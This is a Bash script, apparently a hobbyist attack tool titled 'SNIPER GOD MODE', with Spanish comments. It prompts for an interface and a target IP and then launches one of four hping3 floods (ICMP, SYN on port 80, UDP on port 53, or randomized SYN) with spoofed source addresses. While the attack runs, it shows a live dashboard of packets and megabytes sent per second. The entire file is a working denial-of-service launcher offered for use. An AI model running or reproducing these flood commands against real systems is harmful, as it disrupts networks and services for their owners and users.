#!/bin/bash

# ==========================================
# SNIPER GOD MODE - Dashboard Edition
# Autor: BLEXS
# ==========================================

RED='\033[0;31m'
GREEN='\033[0;32m'
BLUE='\033[0;34m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

if [ "$EUID" -ne 0 ]; then 
    echo -e "${RED}[!] Error: Necesitas ser root (sudo).${NC}"
    exit 1
fi

# Función para detener procesos al salir (Ctrl+C)
trap_ctrl_c() {
    echo -e "\n${RED}[!] Deteniendo ataque...${NC}"
    if [ -n "$HPING_PID" ]; then
        kill "$HPING_PID" 2>/dev/null
        wait "$HPING_PID" 2>/dev/null
    fi
    tput cnorm # Restaurar cursor
    echo -e "${GREEN}Ataque finalizado con éxito.${NC}"
    exit 0
}

trap trap_ctrl_c SIGINT

# --- CONFIGURACIÓN DE INTERFAZ ---
clear
echo -e "${BLUE}=========================================${NC}"
echo -e "${BLUE}🎛️  SELECTOR DE INTERFAZ (MONITOR)${NC}"
AVAILABLE_IFACES=$(ip -o link show | awk -F': ' '{print $2}' | grep -v "lo")
i=1
declare -A IFACE_MAP
for iface in $AVAILABLE_IFACES; do
    IP_ADDR=$(ip -o -f inet addr show dev "$iface" 2>/dev/null | awk '{print $4}' | cut -d/ -f1 | head -n1)
    [ -z "$IP_ADDR" ] && IP_ADDR="Sin IP"
    echo -e "    [$i] ${GREEN}$iface${NC} \t($IP_ADDR)"
    IFACE_MAP[$i]=$iface
    ((i++))
done
echo ""
DEFAULT_IFACE=$(ip route | grep default | awk '{print $5}' | head -n 1)
read -p "Selecciona NÚMERO (Enter para $DEFAULT_IFACE): " SELECTION

if [ -z "$SELECTION" ]; then 
    IFACE=$DEFAULT_IFACE
elif [[ "$SELECTION" =~ ^[0-9]+$ ]] && [ -n "${IFACE_MAP[$SELECTION]}" ]; then 
    IFACE=${IFACE_MAP[$SELECTION]}
else 
    IFACE=$SELECTION
fi

[ -z "$IFACE" ] && exit 1

# --- OBJETIVO ---
echo ""
read -p "🎯 IP Objetivo: " TARGET_IP
[ -z "$TARGET_IP" ] && exit 1

# --- SELECCIÓN DE ATAQUE ---
echo -e "\n${RED}============================================================${NC}"
echo -e "${RED}🔥 SELECCIONA EL TIPO DE ATAQUE${NC}"
echo -e "${RED}============================================================${NC}"
echo "  [1] ICMP Flood (Ping Flood)"
echo "  [2] SYN Flood (Puerto 80)"
echo "  [3] UDP Flood (Puerto 53)"
echo "  [4] ULTRA RANDOM (Syn + Random Source + Random Dest)"
echo ""
read -p "Opción [1-4]: " OPT

CMD=""
case $OPT in
    1) CMD="hping3 --icmp --flood --rand-source $TARGET_IP" ;;
    2) CMD="hping3 -S -p 80 --flood --rand-source $TARGET_IP" ;;
    3) CMD="hping3 --udp -p 53 --flood --rand-source $TARGET_IP" ;;
    4) CMD="hping3 -S --flood --rand-source -d 120 --rand-dest -I $IFACE $TARGET_IP" ;;
    *) echo "Opción inválida"; exit 1 ;;
esac

# --- MOTOR DE VISUALIZACIÓN ---
# Iniciamos hping3 en segundo plano y guardamos su PID
$CMD > /dev/null 2>&1 &
HPING_PID=$!

tput civis # Ocultar cursor para que se vea pro
clear

echo -e "${RED}🚀 ATAQUE INICIADO CONTRA $TARGET_IP${NC}"
echo -e "${YELLOW}Presiona Ctrl+C para detener.${NC}"
echo ""
echo -e "${BLUE}📡 MONITOR DE TRÁFICO EN VIVO ($IFACE)${NC}"
echo "--------------------------------------------------"

# Variables para calcular velocidad
RX_PREV=$(cat /sys/class/net/$IFACE/statistics/tx_bytes)
PKT_PREV=$(cat /sys/class/net/$IFACE/statistics/tx_packets)
START_TIME=$(date +%s)

while kill -0 $HPING_PID 2>/dev/null; do
    # Obtener datos actuales
    RX_NOW=$(cat /sys/class/net/$IFACE/statistics/tx_bytes)
    PKT_NOW=$(cat /sys/class/net/$IFACE/statistics/tx_packets)
    
    # Cálculos matemáticos (Bash puro)
    # Bytes por segundo
    BPS=$((RX_NOW - RX_PREV))
    # Paquetes por segundo (PPS)
    PPS=$((PKT_NOW - PKT_PREV))
    # Convertir a KB/s o MB/s para legibilidad
    MBPS=$(echo "scale=2; $BPS / 1024 / 1024" | bc 2>/dev/null)
    if [ -z "$MBPS" ]; then MBPS="0"; fi # Fallback si bc no está instalado

    # Tiempo transcurrido
    CURRENT_TIME=$(date +%s)
    ELAPSED=$((CURRENT_TIME - START_TIME))

    # Actualizar valores previos
    RX_PREV=$RX_NOW
    PKT_PREV=$PKT_NOW

    # Visualización (Sobrescribe las líneas anteriores)
    echo -e "\033[4A" # Mover cursor 4 líneas arriba
    echo -e "⏱️  Tiempo:      ${CYAN}${ELAPSED}s${NC}"
    echo -e "💣 Paquetes/seg: ${RED}${PPS} pps${NC}           "
    echo -e "📉 Tráfico/seg:  ${YELLOW}${MBPS} MB/s${NC}        "
    echo -e "🖥️  Estado:       ${GREEN}EN EJECUCIÓN [PID: $HPING_PID]${NC}"
    
    sleep 1
done

tput cnorm # Restaurar cursor
